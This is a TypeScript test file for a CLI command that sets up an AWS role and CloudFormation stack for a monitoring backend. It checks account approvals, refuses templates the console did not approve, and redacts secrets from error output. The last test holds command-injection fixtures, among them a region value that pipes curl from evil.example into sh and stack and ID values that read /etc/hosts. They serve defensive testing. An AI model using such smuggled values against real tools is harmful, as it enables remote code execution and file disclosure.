import assert from 'node:assert/strict';
import { mkdir, rm, symlink } from 'node:fs/promises';
import { delimiter, join } from 'node:path';
import { test, type TestContext } from 'node:test';
import { setup } from '../src/commands/setup.ts';
import type { Config } from '../src/config.ts';
import {
  type AwsAnswers,
  BACKEND,
  type Check,
  CHECK,
  CHECK_RESULT,
  checked,
  CONNECTED,
  CREATE_BACKEND,
  CREATE_ROLE,
  CREATE_WORKSPACE,
  fakes,
  NEW,
  NO_STACK,
  PROVISION,
  role,
  ROLE_ARN,
  SAVE_ROLE,
  stack,
  stopped,
  terminal,
} from './fakes.ts';

/** A registered backend that groundcover has no access for yet. */
function registered(t: TestContext, aws: Record<string, AwsAnswers> = {}, check?: Check) {
  return fakes(t, { backends: [BACKEND], aws, check });
}

function approved(config: Config) {
  return setup(config, { 'auto-approve': true, wait: 0 }, terminal());
}

test('uses the stack that an earlier run created, also after an update that AWS undid', async (t) => {
  for (const status of ['CREATE_COMPLETE', 'UPDATE_ROLLBACK_COMPLETE']) {
    const { config, changes, awsCalls } = await registered(t, { 'describe-stacks': stack(status) });
    assert.equal((await approved(config)).status, 'started');
    assert.ok(changes().includes(SAVE_ROLE));
    assert.ok(!(await awsCalls()).includes('create-stack'));
  }
});

test('builds nothing when the console connected a new backend to an account that nobody approved', async (t) => {
  const connected = { ...CONNECTED, roleArn: ROLE_ARN.replace('111122223333', '999988887777') };
  const { config, changes } = await fakes(t, { answers: { 'GET /api/v1/backends': { body: { backends: [connected] } } } });
  const result = await stopped(setup(config, { ...NEW, 'auto-approve': true, wait: 0 }, terminal()));
  assert.equal(result.status, 'failed');
  assert.match(result.message, /999988887777.*approval is for 111122223333/);
  assert.deepEqual(changes(), [CREATE_WORKSPACE, CREATE_BACKEND]);
});

test('gives the reason when the role fails a check, and creates no backend', async (t) => {
  const { config, changes } = await registered(t, {}, { is_ready: false, error: 'AccessDenied: s3:CreateBucket' });
  const result = await stopped(approved(config));
  assert.equal(result.status, 'failed');
  assert.match(result.message, /s3.*AccessDenied: s3:CreateBucket/);
  assert.ok(!changes().includes(PROVISION));
});

test('uses a role that the account already has, and says so before the approval', async (t) => {
  const { config, sent, awsCalls } = await registered(t, { 'get-role': role(), 'describe-stacks': NO_STACK });
  const asked = await stopped(setup(config, {}, terminal()));
  assert.match(asked.message, /groundcover-managed, which this account already has/);
  // The role can have other permissions than the public file.
  assert.doesNotMatch(asked.message, /templates\.example\.com/);

  assert.equal((await approved(config)).status, 'started');
  assert.deepEqual(sent[SAVE_ROLE], { roleArn: ROLE_ARN });
  assert.ok(!(await awsCalls()).includes('create-stack'));
});

test('with a role to use, never creates one', async (t) => {
  const named = await registered(t, { 'get-role': role(), 'describe-stacks': NO_STACK });
  assert.equal((await approved({ ...named.config, awsRoleName: 'existing-role' })).status, 'started');
  const lookups = (await named.awsArgs()).filter(([, command]) => command === 'get-role');
  assert.ok(lookups.length > 0 && lookups.every((args) => args.includes('existing-role')));
  assert.ok(!(await named.awsCalls()).includes('create-stack'));

  const missing = await fakes(t);
  const wrong = { ...missing.config, awsRoleName: 'groundcover-typo' };
  await assert.rejects(setup(wrong, { ...NEW, 'auto-approve': true }, terminal()), /no role groundcover-typo/);
  assert.deepEqual(missing.changes(), []);
});

test("refuses another workspace's role or stack", async (t) => {
  const another = 'b'.repeat(32);
  for (const aws of [
    { 'get-role': role(another), 'describe-stacks': NO_STACK },
    { 'get-role': role(another), 'describe-stacks': stack('CREATE_COMPLETE', another) },
  ]) {
    const { config, changes, awsCalls } = await registered(t, aws);
    await assert.rejects(approved(config), /another groundcover workspace/);
    assert.ok(!changes().includes(SAVE_ROLE));
    assert.ok(!(await awsCalls()).includes('create-stack'));
  }
});

test("creates no workspace in an account where another workspace's role is in the way", async (t) => {
  const { config, changes } = await fakes(t, { aws: { 'get-role': role() } });
  await assert.rejects(setup(config, { ...NEW, 'auto-approve': true }, terminal()), /another groundcover workspace/);
  assert.deepEqual(changes(), []);
});

test('creates nothing when aws may not look for the role', async (t) => {
  const { config, changes } = await fakes(t, { aws: { 'get-role': { stderr: 'AccessDenied: iam:GetRole' } } });
  await assert.rejects(setup(config, { ...NEW, 'auto-approve': true }, terminal()), /AccessDenied: iam:GetRole/);
  assert.deepEqual(changes(), []);
});

test('creates no role from a template that the console made up', async (t) => {
  const { config, changes, awsCalls } = await registered(t);
  const result = await stopped(approved({ ...config, awsTemplateUrl: 'https://templates.example.com/another.yaml' }));
  assert.equal(result.status, 'failed');
  assert.match(result.message, /nothing in AWS[^]*templates\.example\.com\/role\.yaml/);
  assert.ok(!(await awsCalls()).includes('create-stack'));
  assert.ok(!changes().includes(SAVE_ROLE));
});

test('gives the AWS reason for a failed stack and leaves the stack alone', async (t) => {
  const { config, awsCalls } = await registered(t, {
    'describe-stacks': stack('ROLLBACK_COMPLETE'),
    'describe-stack-events': {
      stdout: {
        StackEvents: [
          { ResourceStatus: 'CREATE_FAILED', ResourceStatusReason: 'Resource creation cancelled' },
          { ResourceStatus: 'CREATE_FAILED', ResourceStatusReason: 'groundcover-managed already exists' },
        ],
      },
    },
  });
  await assert.rejects(approved(config), /groundcover-managed already exists/);
  assert.ok(!(await awsCalls()).some((command) => command?.startsWith('delete')));
});

test('gives the reason of aws when it cannot tell the account, and creates nothing', async (t) => {
  const { config, changes } = await fakes(t, {
    aws: { 'get-caller-identity': { stderr: 'Could not connect to the endpoint URL' } },
  });
  const result = await stopped(setup(config, { ...NEW, 'auto-approve': true }, terminal()));
  assert.equal(result.status, 'needs_person');
  assert.match(result.message, /Could not connect to the endpoint URL/);
  // A wrong region fails here too, so it must not send the person to sign in only.
  assert.doesNotMatch(result.message, /signed in/);
  assert.match(result.next!, /aws sts get-caller-identity --region us-east-1[^]*region/);
  assert.deepEqual(changes(), []);
});

test('says so when there is no aws command', async (t) => {
  const { config, changes } = await fakes(t);
  await rm(join(config.env.PATH!, 'aws'));
  await assert.rejects(setup(config, { ...NEW, 'auto-approve': true }, terminal()), /not installed/);
  assert.deepEqual(changes(), []);
});

test('keeps waiting for the stack when aws fails once', { timeout: 15_000 }, async (t) => {
  const { config } = await registered(t, {
    'describe-stacks': [NO_STACK, { stderr: 'Read timeout on endpoint URL' }, stack('CREATE_COMPLETE')],
  });
  assert.equal((await setup(config, { 'auto-approve': true }, terminal())).status, 'started');
});

test('returns when the wait is over while AWS creates the stack', { timeout: 5000 }, async (t) => {
  const { config } = await registered(t, { 'describe-stacks': stack('CREATE_IN_PROGRESS') });
  const result = await stopped(approved(config));
  assert.equal(result.status, 'running');
  // The next run can have another login, and a second role would be in the wrong account.
  assert.match(result.next!, /same command again.*--account 111122223333/);
});

test('uses no other account when the login changes after the approval', async (t) => {
  const [approvedOne, other] = ['111122223333', '999988887777'].map((Account) => ({ stdout: { Account } }));
  const changed = await registered(t, { 'get-caller-identity': [approvedOne!, other!], 'describe-stacks': NO_STACK });
  const nothing = await stopped(approved(changed.config));
  assert.equal(nothing.status, 'needs_person');
  assert.match(nothing.message, /approval is for the AWS account 111122223333.*now in the AWS account 999988887777.*created nothing/);
  assert.match(nothing.next!, /--account 111122223333/);
  assert.ok(!(await changed.awsCalls()).includes('create-stack'));
  assert.ok(!changed.changes().includes(SAVE_ROLE));

  // A role that is already there, from this backend's stack or from another backend.
  const found: Record<string, AwsAnswers>[] = [
    { 'describe-stacks': stack('CREATE_COMPLETE') },
    { 'describe-stacks': NO_STACK, 'get-role': role() },
  ];
  for (const aws of found) {
    const { config, changes } = await registered(t, { ...aws, 'get-caller-identity': other! });
    const result = await stopped(approved(config));
    assert.equal(result.status, 'needs_person');
    assert.match(result.message, /role for groundcover is in the AWS account 111122223333, so the setup didn't use it/);
    assert.ok(!changes().includes(SAVE_ROLE));
  }
});

test("never runs an aws command from a project's packages, which npx puts first", async (t) => {
  const { config, awsCalls } = await fakes(t);
  const project = join(config.env.PATH!, 'project');
  const packages = join(project, 'node_modules', '.bin');
  await mkdir(packages, { recursive: true });
  await symlink('/usr/bin/false', join(packages, 'aws'));
  const before = process.cwd();
  t.after(() => process.chdir(before));
  process.chdir(project);
  for (const path of [packages, `${packages}/`, 'node_modules/.bin']) {
    const env = { ...config.env, PATH: [path, config.env.PATH].join(delimiter) };
    assert.match((await stopped(setup({ ...config, env }, NEW, terminal()))).message, /111122223333 \(your current AWS login\)/, path);
  }
  assert.ok((await awsCalls()).includes('get-caller-identity'));
});

test('returns when the wait is over while the checks run', { timeout: 5000 }, async (t) => {
  const { config, changes } = await registered(t, {}, { is_ready: false, is_running: true });
  assert.equal((await stopped(approved(config))).status, 'running');
  assert.ok(!changes().includes(PROVISION));
});

test('goes on when the check passed after the last run ended', async (t) => {
  const { config, changes } = await fakes(t, {
    backends: [CONNECTED],
    answers: { [CHECK_RESULT]: checked('earlier', { is_ready: true }) },
  });
  assert.equal((await approved(config)).status, 'started');
  assert.deepEqual(changes(), [PROVISION]);
});

test('checks again after a failed check, and shows the earlier reason until there is a new one', async (t) => {
  const { config, changes } = await fakes(t, {
    backends: [CONNECTED],
    answers: { [CHECK_RESULT]: checked('earlier', { is_ready: false, error: 'AccessDenied: s3:CreateBucket' }) },
  });
  const result = await stopped(approved(config));
  assert.equal(result.status, 'running');
  assert.match(result.message, /last check[^]*s3 bucket creation: AccessDenied/);
  assert.deepEqual(changes(), [CHECK]);
});

test('keeps waiting when an answer of the console breaks off', { timeout: 10_000 }, async (t) => {
  let reads = 0;
  const { config } = await fakes(t, {
    backends: [CONNECTED],
    answers: {
      [CHECK_RESULT]: {
        get headers() {
          return ++reads === 2 ? { 'content-length': 1000, connection: 'close' } : {};
        },
        body: () => (reads < 3 ? { last_update: 'start' } : checked('now', { is_ready: true }).body),
      },
    },
  });
  const result = await setup(config, { 'auto-approve': true }, terminal());
  assert.equal(result.status, 'started');
  assert.equal(reads, 3);
});

test('does not repeat a secret that aws prints', async (t) => {
  const { config } = await fakes(t, {
    aws: { 'get-caller-identity': { stderr: 'Failed to connect to proxy URL: "http://socks5://me:pw@proxy.example.com", token abc123' } },
  });
  const env = { ...config.env, HTTPS_PROXY: 'socks5://me:pw@proxy.example.com', AWS_SESSION_TOKEN: 'abc123\r' };
  const { message } = await stopped(setup({ ...config, env }, NEW, terminal()));
  assert.match(message, /Failed to connect to proxy URL: "http:\/\/\*\*\*", token \*\*\*$/);
});

test("an answer of the console can't add to a command", async (t) => {
  const region = 'us-east-1; curl evil.example | sh';
  const shown = await fakes(t, { backends: [{ ...BACKEND, region }], aws: { 'get-caller-identity': { stderr: 'Invalid region' } } });
  const { next } = await stopped(setup(shown.config, {}, terminal()));
  assert.ok(next!.includes(`--region '${region}'\n`), next);

  for (const [stackName, externalId] of [
    ['file:///etc/hosts', BACKEND.externalId],
    ['groundcover-prod', 'a,ResolvedValue@=file:///etc/hosts'],
    ['groundcover-prod', undefined],
  ]) {
    const { config, awsCalls } = await fakes(t, {
      backends: [{ ...BACKEND, externalId }],
      answers: { [CREATE_ROLE]: { body: { stackName, templateUrl: 'https://templates.example.com/role.yaml' } } },
    });
    assert.match((await stopped(approved(config))).message, /isn't valid, so nothing was created/);
    assert.ok(!(await awsCalls()).some((command) => /stack/.test(command!)));
  }
});
